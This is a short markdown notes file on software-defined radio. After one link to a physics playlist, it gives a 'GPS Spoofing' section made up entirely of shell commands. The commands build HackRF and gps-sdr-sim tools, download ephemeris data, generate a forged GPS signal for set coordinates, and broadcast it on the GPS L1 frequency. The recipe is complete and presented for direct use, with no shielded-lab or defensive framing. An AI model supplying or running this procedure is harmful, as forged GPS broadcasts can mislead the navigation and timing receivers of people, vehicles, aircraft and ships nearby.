# SDR

## Waves (intro Physics)
https://www.youtube.com/playlist?list=PL-QzaGk0yxEuWrFyKFvOhhpuM4kd0IJD0


## GPS Spoofing
```bash
mkdir gpspoof && cd gpspoof


# Compile hackrf_transfer
git clone https://github.com/mossmann/hackrf
mkdir -p hackrf/host/build
cd hackrf/host/build
cmake .. && make
./hackrf-tools/src/hackrf_transfer -h
cd ../../..

# Compile gps-sdr-sim
git clone https://github.com/osqzss/gps-sdr-sim
cd gps-sdr-sim
gcc gpssim.c -lm -O3 -o gps-sdr-sim
./gps-sdr-sim -h

# Download latest GPS ephemeris
wget ftp://cddis.gsfc.nasa.gov/gnss/data/daily/2019/040/19s/yar20400.19s.Z
7z x yar20400.19s.Z

# Generate GPS bin
gps-sdr-sim -b 8 -e yar20400.19s -l "-16.495008,-151.754807,100"
cd ..

# Broadcast
hackrf/host/build/hackrf-tools/src/hackrf_transfer -t gps-sdr-sim/gpssim.bin -f 1575420000 -s 2600000 -a 1 -x 0
```